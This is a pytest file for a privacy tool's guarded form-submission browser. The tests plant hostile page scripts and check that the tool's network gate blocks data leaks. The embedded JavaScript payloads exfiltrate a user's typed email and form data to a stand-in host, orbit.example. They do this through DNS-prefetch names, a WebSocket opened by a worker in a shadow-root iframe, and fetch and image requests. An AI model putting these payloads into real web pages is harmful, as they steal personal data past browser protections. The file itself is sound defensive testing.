"""Attacker's proofs, third review: ways out that the form window doesn't see, through the real
gate, over HTTPS, with made-up names that all live on 127.0.0.1."""

import contextlib
import time

import pytest

from stealth.cases.state import get_case
from stealth.core.errors import StealthError
from stealth.forms import flow
from stealth.inbox import verify
from tests.forms_helpers import prepared, removal, sent
from tests.test_forms_gate import internet, world  # noqa: F401

pytestmark = pytest.mark.usefixtures("held_back_features_on")

HEX = "[...new TextEncoder().encode(f.email.value)].map(b=>b.toString(16).padStart(2,'0')).join('')"
TYPED = b"test.person@example.org".hex()


@pytest.fixture
def looked_up(internet, monkeypatch):  # noqa: F811
    """Every name Stealth's own gate looks up. Any name under the company's exists."""
    names, asked = internet[0], []

    def resolve(host):
        asked.append(host)
        return names.get(host) or ["8.8.8.8"]

    monkeypatch.setattr(verify, "_resolve", resolve)
    return asked


@pytest.mark.parametrize("rel", ["preconnect", "dns-prefetch"])
def test_a_look_up_carries_the_details(world, looked_up, rel):  # noqa: F811
    """The page stops its own submission and puts the email address in a name instead."""
    (profile, case, window, brokers), site, _, _ = world
    site.pages["/"] = removal(
        more="<script>f.addEventListener('submit',e=>{e.preventDefault();"
        f"const l=document.createElement('link');l.rel='{rel}';"
        f"l.href='https://'+{HEX}+'.orbit.example';document.head.append(l)}})</script>"
    )
    item = prepared(profile, case, window, brokers)
    assert not item.plan.blockers
    out = sent(profile, item, window)
    left = [h for h in looked_up if TYPED in h]
    print("OUTCOME", out, "maybe", flow.may_have_gone(profile, get_case(profile.conn, case.id)))
    assert not left, f"looked up {left} while saying: {out.reason}"


def test_a_worker_from_a_frame_the_lock_misses(world):  # noqa: F811
    """A frame inside a shadow root isn't found by querySelectorAll, so it never gets the lock,
    and a worker started from it after Send opens a socket of its own."""
    (profile, case, window, brokers), site, _, _ = world
    site.pages["/blank"] = "<!doctype html><p>x"
    site.pages["/"] = removal(
        more="<div id=h></div><script>const r=h.attachShadow({mode:'open'});"
        "r.innerHTML='<iframe src=/blank></iframe>';const w=r.querySelector('iframe');"
        "f.addEventListener('submit',e=>{e.preventDefault();"
        "const v=w.contentWindow;const u=v.URL.createObjectURL(new v.Blob(["
        "`onmessage=e=>new WebSocket('wss://www.orbit.example/ww?'+e.data)`]));"
        "new v.Worker(u).postMessage(''+new URLSearchParams(new FormData(f)))})</script>"
    )
    item = prepared(profile, case, window, brokers)
    assert not item.plan.blockers
    out = sent(profile, item, window)
    print("OUTCOME", out)
    assert not site.seen_details(), f"{site.seen_details()} while saying: {out.reason}"


def test_a_pages_own_blank_frame_reaches_the_robot_checks_maker(world):  # noqa: F811
    (profile, case, window, brokers), site, other, _ = world
    site.pages["/"] = removal(
        '<div class="g-recaptcha" data-sitekey="k"></div>',
        more="<iframe id=own srcdoc='<p>x'></iframe><script>"
        "f.addEventListener('submit',e=>{e.preventDefault();own.contentWindow.fetch("
        "'https://www.google.com/recaptcha/x?'+new URLSearchParams(new FormData(f)),"
        "{mode:'no-cors'});const i=own.contentDocument.createElement('img');"
        "i.src='https://www.google.com/recaptcha/i?'+new URLSearchParams(new FormData(f));"
        "own.contentDocument.body.append(i)})</script>",
    )
    item = prepared(profile, case, window, brokers)
    assert item.plan.robot_check and not item.plan.blockers
    flow.hand_over(profile, item, window)
    window._call(lambda: window._page.click("form > button"))
    time.sleep(2)
    with contextlib.suppress(StealthError):
        print("OUTCOME", flow.sent_by_person(profile, item, window), window.nothing_sent)
    assert not other.seen_details(), other.seen_details()
